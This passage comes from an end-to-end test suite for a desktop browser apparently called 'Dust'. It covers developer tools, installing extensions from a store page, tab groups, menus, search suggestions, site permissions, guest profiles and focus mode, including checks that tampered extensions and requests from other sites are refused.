    if (/copilot|welcome/i.test(text)) throw new Error(text.match(/.{60}(copilot|welcome).{30}/i)?.[0]);
    const wide = await inner("/link", "innerWidth"); await click('#page-widths [data-width="390"]'); await until("a phone", async () => await inner("/link", "innerWidth") === Math.min(390, wide)); await click('#page-widths [data-width=""]'); await until("wide again", async () => await inner("/link", "innerWidth") === wide);
    await click('#page-widths [data-width="390"]'); await until("a phone again", async () => (await state()).tools.page === 390); await send("tools_close"); await until("closed", async () => !(await toolsPage()) && await inner("/link", "innerWidth") > wide);
  });
  await test("developer tools are never empty, however often they open", async () => {
    await go(base + "/link", "Link");
    for (let i = 0; i < 8; i++) {
      await send("shortcut", { name: "dev_tools" }); const t = await until("their page", toolsPage, 15000);
      const drawn = when => until(`drawn ${when}, time ${i + 1}`, async () => run(t, "document.visibilityState === 'visible' && !!document.querySelector('.root-view') && new Promise(ok => { requestAnimationFrame(() => ok(true)); setTimeout(() => ok(false), 1000); })"), 6000);
      await drawn("at first");
      if (i % 3 === 0) { await send("new_tab"); await until("hidden", async () => !(await state()).tools); await sleep(400); await send("close_tab", { id: (await state()).active }); await until("back", async () => (await state()).tools); await sleep(300); await drawn("after another tab"); }
      await send("shortcut", { name: "dev_tools" }); await until("closed", async () => !(await state()).tools && !(await toolsPage())); await sleep(300);
    }
  });
  await test("closing a tab closes its developer tools too", async () => {
    await send("go", { text: base + "/second", new_tab: true }); await until("page", async () => (await state()).tabs.length === 2 && !(await state()).loading);
    await send("shortcut", { name: "dev_tools" }); await until("open", async () => (await state()).tools && await toolsPage(), 15000);
    await send("close_tab", { id: (await state()).active }); await until("gone", async () => (await state()).tabs.length === 1 && !(await toolsPage()));
  });
  await test("Inspect in a page's menu opens the developer tools beside it", async () => {
    await go(base + "/link", "Link"); const t = await site("/link");
    for (const type of ["mousePressed", "mouseReleased"]) await cdp(t, "Input.dispatchMouseEvent", { type, x: 200, y: 300, button: "right", clickCount: 1 });
    await popupOpen("Inspect"); await sleep(400); await pick("Inspect"); await until("open", async () => (await state()).tools, 15000); await send("tools_close"); await until("closed", async () => !(await toolsPage()));
  });
  await test("developer tools can have their own window, and come back", async () => {
    await go(base + "/link", "Link"); await send("shortcut", { name: "dev_tools" }); await until("open", async () => (await state()).tools, 15000);
    await click("#tools-window"); await until("own window", async () => !(await state()).tools && await toolsPage());
    await send("tools_side", { side: "right" }); await until("back", async () => (await state()).tools);
    await send("tools_close"); await until("closed", async () => !(await toolsPage()));
  });
  const manifest = more => JSON.stringify({ manifest_version: 3, name: "From the store", version: "1.0", content_scripts: [{ matches: ["http://127.0.0.1/*"], js: ["c.js"] }], action: { default_popup: "p.html" }, icons: { 48: "i.png" }, ...more });
  const dot = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAIAAACQkWg2AAAAFklEQVR4nGM4YSNCEmIY1TCqYfhqAACQMxgQN89sbgAAAABJRU5ErkJggg==", "base64");
  const files = { "manifest.json": manifest(), "c.js": "document.documentElement.dataset.store = 'here'", "p.html": "<title>Its popup</title>popup", "i.png": dot, "_metadata/verified_contents.json": "[]" };
  await test("an extension is added straight from its page in Chrome's store, and keeps its number", async () => {
    const good = makeCrx(files); crxFiles.set(good.id, good.file);
    await go(base, "Home"); await seen("no offer elsewhere", `$("store").hidden`);
    await go(`${base}/detail/from-the-store/${good.id}`, "In the store"); await seen("offered", `!$("store").hidden && $("store-add").textContent === "Add to Dust"`);
    await click("#store-add"); const text = await popupOpen("From the store"); if (!text.includes("http://127.0.0.1/*")) throw new Error(text);
    await sleep(500); await pick("Add extension");
    const e = await until("listed", async () => (await state()).extensions[0], 15000);
    same([e.id, e.store], [good.id, true], "number"); await seen("said so", `$("store-text").textContent === "You have this extension."`);
    await seen("its button, with its picture", `!!document.querySelector('#buttons [data-button="ext:${good.id}"] img')`);
    const runs = async () => { await go(base + "/second", "Second"); await go(base, "Home"); return await run(await site(base + "/"), "document.documentElement.dataset.store ?? null") === "here"; };
    await until("runs", runs); await stop(); await launch(); await go(base, "Home"); await until("still runs after a restart", runs);
    await click(`[data-button="ext:${good.id}"]`); await until("its popup", async () => { const s = await state(); return s.tabs.find(t => t.id === s.active).title === "Its popup"; });
    await send("close_tab", { id: (await state()).active });
    await send("extension_update", { id: good.id }); await until("nothing newer", async () => (await state()).notice.includes("already the newest"));
    same(fs.readdirSync(path.join(dir, "Extensions")).length, 1, "copies");
  });
  await test("the store page's own button adds too, but no other site can ask for that", async () => {
    const press = async part => { const t = await site(part); for (const type of ["mousePressed", "mouseReleased"]) await cdp(t, "Input.dispatchMouseEvent", { type, x: 60, y: 50, button: "left", buttons: 1, clickCount: 1 }); };
    const id = (await state()).extensions[0].id, asked = storeRequests.length;
    await go(`${base}/detail/x/${id}`, "In the store"); await send("notice_done"); await press("/detail/"); await until("asked the store", () => storeRequests.length === asked + 1); await until("answered", async () => (await state()).notice.includes("already the newest"));
    await go(base + "/second", "Second"); await run(await site("/second"), 'document.body.innerHTML = "<a href=dust-add: style=position:fixed;left:40px;top:40px;font-size:30px>press</a>"'); await press("/second"); await sleep(600);
    same([storeRequests.length, (await state()).address.includes("/second")], [asked + 1, true], "another site");
  });
  await test("a file from the store that was changed, or is another one, is refused", async () => {
    const before = storeRequests.length, bad = makeCrx(files, { spoil: true }), other = makeCrx(files); crxFiles.set(bad.id, bad.file); crxFiles.set("a".repeat(32), other.file);
    for (const id of [bad.id, "a".repeat(32)]) { await go(`${base}/detail/x/${id}`, "In the store"); await send("notice_done"); await click("#store-add"); await until("refused", async () => (await state()).notice.includes("security check")); }
    await go(`${base}/detail/x/${"b".repeat(32)}`, "In the store"); await click("#store-add"); await until("not there", async () => (await state()).notice.includes("no file"));
    same([storeRequests.length - before, (await state()).extensions.length, fs.readdirSync(path.join(dir, "Extensions")).length], [3, 1, 1], "nothing added");
  });
  await test("the list of extensions opens, switches and pins each of them", async () => {
    await go(base, "Home"); const e = (await state()).extensions[0], on = async () => (await state()).extensions[0].on;
    await click('[data-button="extensions"]'); const text = await popupOpen("Allow extensions"); for (const part of ["From the store", "On some websites", "Discover more extensions", "Manage extensions"]) if (!text.includes(part)) throw new Error(text);
    const press = async selector => run(await popup(), `document.querySelector(${JSON.stringify(selector)}).click()`);
    await press(".extension .flip"); await until("off", async () => !await on()); await popupOpen("Off"); await press(".allow .flip"); await until("all on", on); await popupOpen("On some websites"); await press(".allow .flip"); await until("all off", async () => !await on()); await press(".extension .flip"); await until("on", on);
    await popupOpen("On some websites"); await press(".extension .open"); await until("its popup", async () => { const s = await state(); return s.tabs.find(t => t.id === s.active).title === "Its popup"; }); await popupGone(); await send("close_tab", { id: (await state()).active });
    await click('[data-button="extensions"]'); await popupOpen(e.name); await press(".extensions .head .icon"); await popupGone();
  });
  await test("toolbar buttons are pinned, unpinned and moved by hand", async () => {
    await go(base, "Home"); const e = (await state()).extensions[0], own = "ext:" + e.id;
    const names = async () => run(await ui(), `[...$("buttons").children].map(b => b.dataset.button)`), has = async (name, on) => until(`${name} ${on}`, async () => (await names()).includes(name) === on);
    const right = async name => run(await ui(), `document.querySelector('[data-button="${name}"]').dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 900, clientY: 60 }))`);
    await has("print", false); await right("media"); await popupOpen("Unpin from toolbar"); await pick("Unpin from toolbar"); await popupGone(); await has("media", false);
    await run(await ui(), `$("home").dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 100, clientY: 60 }))`);
    await popupOpen("Toolbar buttons"); await pick("Print"); await has("print", true); await popupOpen("Toolbar buttons"); await pick("Music and video"); await has("media", true); await popupOpen("Toolbar buttons"); await popupKey("Escape", 27); await popupGone();
    await click('[data-button="extensions"]'); await popupOpen("From the store"); await run(await popup(), `document.querySelector(".extension .pin").click()`); await has(own, false);
    await popupOpen("From the store"); await run(await popup(), `document.querySelector(".extension .pin").click()`); await has(own, true); await popupKey("Escape", 27); await popupGone();
    const place = async name => run(await ui(), `(r => [r.left + r.width / 2, r.top + r.height / 2])(document.querySelector('[data-button="${name}"]').getBoundingClientRect())`);
    const mouse = async (type, [x, y], buttons) => cdp(await ui(), "Input.dispatchMouseEvent", { type, x, y, button: "left", buttons, clickCount: 1 });
    const before = await run(await ui(), `[...$("buttons").children].filter(b => b.offsetWidth).map(b => b.dataset.button)`), from = await place(before[2]), to = await place(before[0]), known = (await state()).panel;
    await mouse("mouseMoved", from, 0); await mouse("mousePressed", from, 1); for (const part of [0.3, 0.7, 1.1]) await mouse("mouseMoved", [from[0] + (to[0] - from[0]) * part, from[1]], 1);
    await mouse("mouseReleased", [to[0] + (to[0] - from[0]) * 0.1, from[1]], 0);
    await until("carried to the front", async () => { const now = (await state()).look.buttons; return now[0] === before[2] && now[1] === before[0]; }); same((await state()).panel, known, "a carried button is not pressed");
    await stop(); await launch(); same((await names())[0], before[2], "after a restart");
    send("extension_remove", { id: e.id }); await popupOpen("Remove"); await sleep(500); await pick("Remove"); await has(own, false); same((await state()).look.buttons.includes(own), false, "its button");
  });
  part = 7;
  const row = async () => (await state()).tabs.map(t => t.title[0] + (t.group ? "*" : "")).join("");
  const named = async title => (await state()).tabs.find(t => t.title === title).id;
  const box = async title => run(await ui(), `(r => ({ left: r.left, width: r.width, y: r.top + r.height / 2 }))(tabNodes.get(${await named(title)}).node.getBoundingClientRect())`);
  /** Carries a tab by its middle until its left edge is at this place. */
  const carryTab = async (title, left, check) => {
    await sleep(350); const b = await box(title), view = await ui(), x = b.left + b.width / 2, by = left - b.left;
    const mouse = (type, x, buttons) => cdp(view, "Input.dispatchMouseEvent", { type, x, y: b.y, button: "left", buttons, clickCount: 1 });
    await mouse("mousePressed", x, 1); for (const part of [0.1, 0.4, 0.7, 1]) { await mouse("mouseMoved", x + by * part, 1); await sleep(40); }
    if (check) await check(); await mouse("mouseReleased", x + by, 0); await sleep(250);
  };
  await test("a tab is dragged into a group from either side, and out again", async () => {
    await go(base, "Home");
    for (const [p, t] of [["/second", "Second"], ["/box", "Box"], ["/link", "Link"]]) { await send("go", { text: base + p, new_tab: true }); await until(t, async () => { const s = await state(); return s.tabs.find(x => x.id === s.active).title === t && !s.loading; }); }
    await send("tab_menu", { id: await named("Second"), x: 50, y: 30 }); await popupOpen("Add to new group"); await pick("Add to new group"); await popupOpen("Ungroup"); await popupKey("Escape", 27); await popupGone();
    same(await row(), "HS*BL", "at first");
    const slot = async title => (await box(title)).left;
    await carryTab("Box", await slot("Box") - 40, async () => { if (!await run(await ui(), `!!tabNodes.get(${await named("Box")}).node.dataset.color`)) throw new Error("it does not show that it would join"); });
    await until("joined from the right", async () => await row() === "HS*B*L");
    await carryTab("Home", await slot("Home") + 40); await until("joined from the left", async () => await row() === "H*S*B*L");
    await carryTab("Home", await slot("Home") + 3); same(await row(), "H*S*B*L", "a small move changes nothing");
    await carryTab("Box", await slot("Box") + 40); await until("left it to the right", async () => await row() === "H*S*BL");
    await carryTab("Home", await slot("Home") - 40); await until("left it at the edge of the row", async () => await row() === "HS*BL");
    const s = await box("Second"), l = await box("Link"); await carryTab("Link", s.left + s.width - 50 + 2); await until("carried far", async () => await row() === "HS*L*B");
    await carryTab("Box", (await slot("Box")) + 45); same(await row(), "HS*L*B", "an ungrouped tab at the end stays ungrouped");
  });
  await test("a tab dropped on a folded group goes into it, and the group opens", async () => {
    await send("select_tab", { id: await named("Box") }); await send("fold_group", { group: (await state()).groups[0].id }); await until("folded", async () => (await state()).groups[0].folded);
    await sleep(400); await carryTab("Box", (await box("Box")).left - 25); await until("in it", async () => { const s = await state(); return s.tabs.find(t => t.title === "Box").group && !s.groups[0].folded; });
  });
  const pinned = async name => (await state()).look.buttons.includes(name);
  await test("a left click pins from the menu, the profile menu and a side panel", async () => {
    const click = async label => run(await popup(), `document.querySelector('[aria-label$=": ${label}"]').click()`);
    await send("menu", { x: 600, y: 60 }); await popupOpen("New tab"); const was = await pinned("print"); await click("Print"); await until("changed", async () => await pinned("print") !== was);
    await popupOpen("New tab"); await click("Print"); await until("back", async () => await pinned("print") === was); await popupOpen("New tab"); await more("More", "Toolbar buttons"); await pick("Toolbar buttons"); await popupOpen("Private window"); await popupKey("Escape", 27); await popupGone();
    await send("profile_menu", { x: 600, y: 60 }); await popupOpen("Manage profiles"); await click("Profile"); await until("unpinned", async () => !await pinned("profile")); await popupOpen("Manage profiles"); await click("Profile"); await until("pinned", () => pinned("profile")); await popupKey("Escape", 27); await popupGone();
    await send("panel", { name: "history" }); await until("panel", async () => (await state()).panel); const on = await pinned("history");
    await run(await ui(), '$("panel-pin").click()'); await until("other", async () => await pinned("history") !== on); await run(await ui(), '$("panel-pin").click()'); await until("same", async () => await pinned("history") === on); await send("panel", { name: null });
  });
  await test("a menu closes by itself when the mouse leaves it, and at a press anywhere else", async () => {
    const mouse = (x, y, down = 0) => fs.writeFileSync(path.join(dir, "mouse"), `${x} ${y} ${down}`);
    const list = async () => { mouse(900, 900); await send("toolbar_menu", { name: null, x: 400, y: 60 }); await popupOpen("Toolbar buttons"); await sleep(300); };
    await list(); await sleep(1200); await popupOpen("Toolbar buttons");
    mouse(20, 60); await sleep(200); await pick("Print"); await popupOpen("Toolbar buttons"); await sleep(200); await popupOpen("Toolbar buttons");
    mouse(900, 900); await popupGone(); await list(); mouse(900, 900, 1); await popupGone(); mouse(900, 900); fs.rmSync(path.join(dir, "mouse"));
  });
  await test("a list opens beside the menu, keeps its place, and Esc closes only the list", async () => {
    await sleep(300); // a menu that has just closed does not open again at once
    await go(base + "/box", "Box"); await send("menu", { x: 700, y: 60 }); await popupOpen("New tab");
    const place = async () => run(await popup(), `(r => [r.left, r.top, r.height])(document.querySelector(".main").getBoundingClientRect())`), before = await place();
    for (const [label, part] of [["Passwords", "Offer to save passwords"], ["History", "Recent"], ["Bookmarks", "Show bookmarks bar"], ["Tab groups", "New group with this tab"], ["Extensions", "Visit Chrome Web Store"], ["Edit", "Select all"], ["Save and share", "Save page as"], ["More", "Task manager"], ["Help", "Keyboard shortcuts"], ["Me", "Open guest profile"]]) {
      await more(label, part); same(await place(), before, `the menu beside "${label}"`);
      same(await run(await popup(), `(f => f.top >= 0 && f.bottom <= document.querySelector(".main").getBoundingClientRect().bottom + 1 && f.right < document.querySelector(".main").getBoundingClientRect().left)(document.querySelector(".fly").getBoundingClientRect())`), true, `place of "${label}"`);
    }
    await popupKey("Escape", 27); same(await run(await popup(), `!document.querySelector(".fly")`), true, "list closed"); await popupOpen("New tab"); await popupKey("Escape", 27); await popupGone();
  });
  await test("the arrow keys go into a list and out of it", async () => {
    await send("menu", { x: 700, y: 60 }); await popupOpen("New tab"); await popupKey("m", 77); await popupKey("m", 77); await popupKey("ArrowRight", 39);
    const at = async () => run(await popup(), "document.activeElement.querySelector('span:not(.icon)').textContent"); same(await at(), "Screen time", "in the list");
    await popupKey("ArrowDown", 40); await popupKey("End", 35); same(await run(await popup(), "!!document.activeElement.closest('.fly')"), true, "stays in it");
    await popupKey("Home", 36); await popupKey("Escape", 27); same(await at(), "More", "back"); await popupKey("Escape", 27); await popupGone();
  });
  await test("closed tabs and settings can be reached from the lists", async () => {
    const n = (await state()).tabs.length; await send("go", { text: base + "/icon", new_tab: true }); await until("opened", async () => { const s = await state(); return s.tabs.length === n + 1 && s.tabs.some(t => t.title === "Icon"); });
    await send("shortcut", { name: "close_tab" }); await until("closed", async () => (await state()).tabs.length === n);
    await send("menu", { x: 700, y: 60 }); await popupOpen("New tab"); await more("History", "Recently closed"); await pick("Icon"); await popupGone(); await until("again", async () => { const s = await state(); return s.tabs.length === n + 1 && s.tabs.find(t => t.id === s.active).title === "Icon"; });
    await send("shortcut", { name: "close_tab" }); await until("one less", async () => (await state()).tabs.length === n);
    for (const [list, label, read] of [["Bookmarks", "Show bookmarks bar", s => s.look.bookmarks_bar], ["Passwords", "Offer to save passwords", s => s.settings.passwords], ["Passwords", "Remember form entries", s => s.settings.autofill]]) {
      const was = read(await state());
      for (const now of [!was, was]) { await send("menu", { x: 700, y: 60 }); await popupOpen("New tab"); await more(list, label); await pick(label); await popupGone(); await until(label, async () => read(await state()) === now); }
    }
  });
  await test("Select all and Cut in the menu act in the page", async () => {
    await go(base + "/icon", "Icon"); await run(await site("/icon"), `window.cuts = 0; b = document.getElementById("box"); b.addEventListener("cut", e => { cuts++; e.preventDefault(); }); b.focus(); b.setSelectionRange(0, 0); 0`);
    const choose = async label => { await send("menu", { x: 700, y: 60 }); await popupOpen("New tab"); await more("Edit", label); await pick(label); await popupGone(); };
    await choose("Select all"); await until("selected", async () => run(await site("/icon"), "b.selectionEnd - b.selectionStart === 11")); await choose("Cut"); await until("cut", async () => run(await site("/icon"), "cuts === 1"));
  });
  await test("the page's picture is copied, and a page of this computer is never sent to be translated", async () => {
    await go(base + "/box", "Box"); const s = await state();
    await send("menu", { x: 700, y: 60 }); await popupOpen("New tab"); same(await run(await popup(), `[...document.querySelectorAll(".item")].find(b => b.textContent.startsWith("Translate") || b.textContent.includes("Translate")).disabled`), true, "translate");
    await pick("Copy picture of the page"); await popupGone(); await until("copied", async () => (await state()).notice.includes("picture of the page")); same((await state()).tabs.length, s.tabs.length, "tabs");
  });
  await test("a guest starts empty, and nothing is left after Exit", async () => {
    await stop(); const folder = path.join(dir, ".dust-guest"); fs.mkdirSync(folder, { recursive: true }); fs.writeFileSync(path.join(folder, "favorites.json"), JSON.stringify([{ url: "https://old.test/", title: "Old", at: 1 }]));
    await launch("--profile", "guest"); const s = await state(); same([s.profile.name, s.favorites.length], ["Guest", 0], "guest");
    await go(base + "/box", "Box"); await until("its data", () => fs.existsSync(path.join(folder, "history.json")));
    await send("profile_menu", { x: 700, y: 60 }); const text = await popupOpen("Close guest profile"); if (/Manage profiles|Add profile/.test(text)) throw new Error(text); await popupKey("Escape", 27); await popupGone();
    child.stopping = true; const gone = new Promise(r => child.on("exit", r)); await send("menu", { x: 700, y: 60 }); await popupOpen("Exit"); await pick("Exit").catch(() => {}); await Promise.race([gone, sleep(20000).then(() => { throw new Error("still running"); })]);
    same(fs.existsSync(folder), false, "its folder"); sockets.clear(); await launch(); same((await state()).profile.name, "Me", "the usual profile");
  });
  await test("a minimized window lets its page rest", async () => {
    await go(base + "/box", "Box"); const seen = async () => run(await site("/box"), "document.visibilityState"); same(await seen(), "visible", "at first");
    const show = how => execFileSync("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", path.join(import.meta.dirname, "minimize.ps1"), "-ProcessId", child.pid, "-How", how]);
    show(7); await until("hidden", async () => await seen() === "hidden"); show(4); await until("visible again", async () => await seen() === "visible");
  });
  part = 8;
  const rows = async () => run(await popup(), `[...document.querySelectorAll(".row > span:nth-child(2)")].map(r => r.textContent)`);
  await test("the search engine's ideas appear while typing, as text, and can be chosen", async () => {
    await go(base + "/slow", "Other"); await go(base, "Home"); await run(await site(base + "/"), `document.cookie = "who=me"`);
    await type("#address", "tea"); await until("ideas", async () => same(await rows(), ["tea", "tea one", "<b>tea</b> two", "tea three"], "rows") ?? true);
    same(await run(await popup(), `[...document.querySelectorAll(".row b")].map(b => b.textContent)`), [" one", " three"], "what is new in them");
    same(guessed.filter(g => g.cookie), [], "cookies sent");
    await uiKey("#address", "ArrowDown"); same(await run(await ui(), `$("address").value`), "tea one", "filled in");
    // An answer that comes late must not move the lines under the arrow keys.
    await type("#address", "slow"); await popupOpen("slow"); await uiKey("#address", "ArrowDown"); await sleep(1900); same((await rows()).length, 2, "a late answer after an arrow key");
    await uiKey("#address", "Escape"); await popupGone();
    await type("#address", "tea"); await popupOpen("tea one"); await run(await popup(), `document.querySelectorAll(".row")[1].dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, button: 0 }))`);
    await popupGone(); await until("the search", async () => (await state()).address === "https://www.google.com/search?q=tea%20one"); await send("stop");
  });
  await test("a late answer never opens a list that was closed, and only the last words are asked about", async () => {
    guessed.length = 0; await go(base, "Home");
    for (const t of ["c", "co", "cof", "coff", "coffee"]) await type("#address", t);
    await until("ideas", async () => (await rows()).includes("coffee one")); same(guessed.map(g => g.words), ["coffee"], "asked");
    await type("#address", "coffee"); await popupOpen("coffee one"); await sleep(300); same(guessed.length, 1, "asked again");
    await type("#address", "slow x"); await type("#address", "slow"); await uiKey("#address", "Escape"); await popupGone(); await sleep(1900); same(await popupText(), "", "list");
  });
  await test("addresses, mail and long numbers are never sent while typing, and nothing is when switched off or private", async () => {
    guessed.length = 0;
    for (const t of ["example.com", "me@example.com", "4111 1111 1111 1111", "https://example.com/a"]) { await type("#address", t); await popupOpen(t); await sleep(350); }
    await send("set_live_search", { on: false }); await until("off", async () => !(await state()).settings.live); await type("#address", "milk"); await popupOpen("milk"); await sleep(350);
    await send("set_live_search", { on: true }); await until("on", async () => (await state()).settings.live); await uiKey("#address", "Escape"); await popupGone();
    const old = (await uis()).map(t => t.id); await send("shortcut", { name: "private_window" });
    const added = await until("private window", async () => (await uis()).find(t => !old.includes(t.id))); await until("ready", async () => run(added, "!!state?.private")); front = (await uis()).findIndex(t => t.id === added.id);
    await send("set_private_search", { name: "DuckDuckGo" }); await until("its own engine", async () => (await state()).settings.used === "DuckDuckGo");
    await type("#address", "juice"); const text = await popupOpen("juice"); await sleep(350); await uiKey("#address", "Escape"); await popupGone();
    await send("shortcut", { name: "close_window" }); front = 0; await until("closed", async () => (await uis()).length === old.length);
    same(guessed.map(g => g.words), [], "sent"); same(text.includes("Search DuckDuckGo"), true, "engine of private windows"); same((await state()).settings.used, "Google", "engine of other windows");
    await send("set_private_search", { name: null }); await until("the same again", async () => (await state()).settings.private_engine === null);
  });
  const own = async () => run(await ui(), `[...document.querySelectorAll("#own-sites .tile:not(.add) .open")].map(b => [b.textContent.slice(b.querySelector(".face").textContent.length), b.title])`);
  const fill = async (name, url) => run(await ui(), `$("site-name").value = ${JSON.stringify(name)}; $("site-url").value = ${JSON.stringify(url)}; $("site-save").click()`);
  await test("sites are added to the homepage by hand, changed, opened and removed", async () => {
    await send("shortcut", { name: "home" }); await until("homepage", async () => run(await ui(), `!!$("add-site")`));
    await click("#add-site"); await until("asked", async () => run(await ui(), `$("site").open && document.activeElement.id === "site-url"`));
    await fill("x", "not an address"); await until("told why", async () => run(await ui(), `$("site-why").textContent.includes("address") && $("site").open`));
    await fill("<i>Mine</i>", base + "/second"); await until("added", async () => same(await own(), [["<i>Mine</i>", base + "/second"]], "sites") ?? !(await run(await ui(), `$("site").open`)));
    await click("#add-site"); await fill("again", base + "/second"); await until("not twice", async () => run(await ui(), `$("site-why").textContent.includes("already")`));
    await fill("", "example.com"); await until("named after its host", async () => same((await own())[1], ["example.com", "https://example.com/"], "second") ?? true);
    await run(await ui(), `document.querySelectorAll("#own-sites .remove")[0].click()`); await until("filled in", async () => run(await ui(), `$("site-url").value.endsWith("/second")`)); await fill("Box", base + "/box");
    await until("changed in its place", async () => same(await own(), [["Box", base + "/box"], ["example.com", "https://example.com/"]], "sites") ?? true);
    await stop(); await launch(); await send("shortcut", { name: "home" }); await until("after a restart", async () => (await own()).length === 2);
    await run(await ui(), `document.querySelectorAll("#own-sites .remove")[1].click()`); await click("#site-remove"); await until("removed", async () => (await own()).length === 1);
    await click("#own-sites .open"); await until("opened", async () => { const s = await state(); return s.view === "web" && s.address === base + "/box"; });
  });
  await test("when Google asks for proof, the same words can be searched for elsewhere", async () => {
    same(await run(await ui(), `state.blocked = "green tea"; state.private = false; showBars(); [$("blocked").hidden, [...$("blocked-ways").children].map(b => b.textContent)]`), [false, ["DuckDuckGo", "Bing", "Brave Search"]], "ways");
    same(await run(await ui(), `state.blocked = "green tea"; state.private = true; showBars(); $("blocked-ways").children.length`), 4, "ways in a private window");
    await send("reload"); await until("gone", async () => run(await ui(), `$("blocked").hidden`)); await send("search_elsewhere", { name: "Bing" }); await sleep(300); same((await state()).address, base + "/box", "a page that is not Google's");
  });
  part = 9;
  const setRight = async (kind, label) => inMenu(`[...document.querySelectorAll(".right")].find(r => r.querySelector(".words span").textContent === "${kind}").querySelectorAll(".segments button").forEach(b => { if (b.textContent === "${label}") b.click(); })`);
  const chips = async () => run(await ui(), `[...document.querySelectorAll(".rule")].map(b => b.textContent.slice(0, -1))`);
  const settingsAt = async name => { await send("shortcut", { name: "settings" }); await until("settings", async () => run(await ui(), `!!$("options")`)); await run(await ui(), `openSection("${name}")`); };
  const where = `new Promise(r => navigator.geolocation.getCurrentPosition(() => r("shared"), e => r(e.code)))`;
  await test("Always allow is kept for the site, shown in its menu and in the settings, and taken back there", async () => {
    await go(base + "/second", "Second"); run(await site("/second"), where).catch(() => {}); await until("asked", async () => (await state()).prompt);
    same((await state()).prompt.always, "Always allow", "third answer"); await sleep(600); await click("#always"); await until("answered", async () => !(await state()).prompt);
    await stop(); await launch(); await go(base + "/second", "Second"); run(await site("/second"), where).catch(() => {}); await sleep(700); same((await state()).prompt, null, "asked again");
    const text = await siteMenu("Location"); same(/Allowed, last used/.test(text), true, "in the menu"); await popupKey("Escape", 27); await popupGone();
    await settingsAt("sites"); await until("listed", async () => (await chips()).includes("Location: allowed"));
    await run(await ui(), `document.querySelector(".rule").click()`); await until("forgotten", async () => (await chips()).length === 0); await send("close_view");
    await go(base + "/second", "Second"); run(await site("/second"), where).catch(() => {}); await until("asked again", async () => (await state()).prompt); await sleep(600); await click("#deny");
  });
  await test("a right is blocked for one site, and for all sites", async () => {
    await go(base + "/", "Home"); await siteMenu(); await way("All permissions"); await popupOpen("Clipboard"); await setRight("Location", "Block"); await popupOpen("Reload the page");
    await inMenu(`document.querySelector(".stale button").click()`); await popupGone(); await go(base + "/", "Home"); same(await run(await site(base + "/"), where), 1, "answer"); same((await state()).prompt, null, "question");
    await siteMenu("Blocked"); await inMenu(`document.querySelector(".undo").click()`); await until("the usual", async () => !(await popupText()).includes("Location")); await popupKey("Escape", 27); await popupGone();
    const everywhere = async block => { await settingsAt("sites"); await until("lists", async () => run(await ui(), `!!document.querySelector('select[data-kind="Geolocation"]') && !!rules`)); await run(await ui(), `{ const s = document.querySelector('select[data-kind="Geolocation"]'); s.value = "${block ? "block" : "ask"}"; s.dispatchEvent(new Event("change")); }`); await until("kept", async () => run(await ui(), `rules.blocked.includes("Geolocation") === ${block}`)); await send("close_view"); };
    await everywhere(true); await go(base + "/second", "Second"); same(await run(await site("/second"), where), 1, "blocked everywhere"); same((await state()).prompt, null, "question"); await everywhere(false);
  });
  await test("a site can be silenced for good, and its pop-up windows allowed", async () => {
    await go(base + "/player", "Player"); await siteMenu(); await way("All permissions"); await popupOpen("Sound"); await setRight("Sound", "Off"); await until("silent", async () => (await state()).tabs[0].muted);
    await go(base + "/second", "Second"); same((await state()).tabs[0].muted, true, "the next page of the site"); await siteMenu(); await way("All permissions"); await setRight("Sound", "On"); await until("heard", async () => !(await state()).tabs[0].muted);
    await setRight("Pop-up windows", "Allow"); await popupKey("Escape", 27); await popupGone(); const n = (await state()).tabs.length;
    await send("go", { text: base + "/popup" }); await until("opened by itself", async () => (await state()).tabs.length === n + 1); same((await state()).prompt, null, "question"); await send("tab_action", { id: (await state()).tabs[0].id, action: "close_others" }); await until("one tab", async () => (await state()).tabs.length === 1);
  });
  await test("the cookies of a site are counted and deleted", async () => {
    await go(base + "/second", "Second"); await run(await site("/second"), `document.cookie = "a=1"; document.cookie = "b=2"; localStorage.x = "1"; 0`); await siteMenu("2 cookies"); await way("Cookies"); await popupOpen("signs you out"); await sleep(500);
    await inMenu(`document.querySelector(".actions .primary").click()`); await popupGone(); await until("gone", async () => run(await site("/second"), `document.cookie === "" && !localStorage.x`));
  });
  await test("what is allowed in a private window is forgotten with it", async () => {
    const old = (await uis()).map(t => t.id); await send("shortcut", { name: "private_window" });
    const added = await until("private window", async () => (await uis()).find(t => !old.includes(t.id))); await until("ready", async () => run(added, "!!state?.private")); front = (await uis()).findIndex(t => t.id === added.id);
    await go(base + "/box?typed", "Typed"); run(await site("/box?typed"), where).catch(() => {}); await until("asked", async () => (await state()).prompt); same((await state()).prompt.always, null, "always"); await sleep(600); await click("#allow");
    await siteMenu("until this tab closes"); await popupKey("Escape", 27); await popupGone(); await send("shortcut", { name: "close_window" }); front = 0; await until("closed", async () => (await uis()).length === old.length);
    await settingsAt("sites"); await sleep(300); same((await chips()).some(c => c.startsWith("Location")), false, "kept"); await send("close_view");
  });
  await test("focus mode asks before another site, saves links and says when time is up", async () => {
    process.env.BROWSER_TEST_MINUTE_MS = "150"; await stop(); await launch(); await go(base + "/", "Home"); await focusOn({ goal: "Report", minutes: 40, stay: true });
    const leave = async url => run(await site(base + "/"), `location.href = "${url}"`).catch(() => {});
    await leave("https://silent.test/a"); await until("asked", async () => (await state()).focus.strayed === "silent.test"); same((await state()).address, base + "/", "still here"); same(await run(await ui(), `$("stray").hidden`), false, "question");
    await click("#stray-later"); await until("saved", async () => { const f = (await state()).focus; return f.later === 1 && !f.strayed; });
    await until("time is up", async () => (await state()).focus.over, 9000); same(await run(await ui(), `[$("over").hidden, $("over-text").textContent.includes("break"), $("over-text").textContent.includes("link you saved")]`), [false, true, true], "said gently"); same((await state()).tabs.length, 1, "nothing ends by itself");
    await click("#over-more"); await until("more time", async () => !(await state()).focus.over); await until("up again", async () => (await state()).focus.over);
    await click("#over-leave"); await until("left", async () => { const s = await state(); return !s.focus && s.tabs.length === 2 && s.address === base + "/"; });
    delete process.env.BROWSER_TEST_MINUTE_MS; await send("tab_action", { id: (await state()).tabs[0].id, action: "close_others" }); await until("one tab", async () => (await state()).tabs.length === 1);
  });
  await test("focus mode mutes the other tabs and gives their sound back", async () => {
    await go(base + "/player", "Player"); await send("go", { text: base + "/second", new_tab: true }); await until("two", async () => (await state()).tabs.length === 2); await send("select_tab", { id: (await state()).tabs[1].id }); await until("second", async () => (await state()).address === base + "/second");
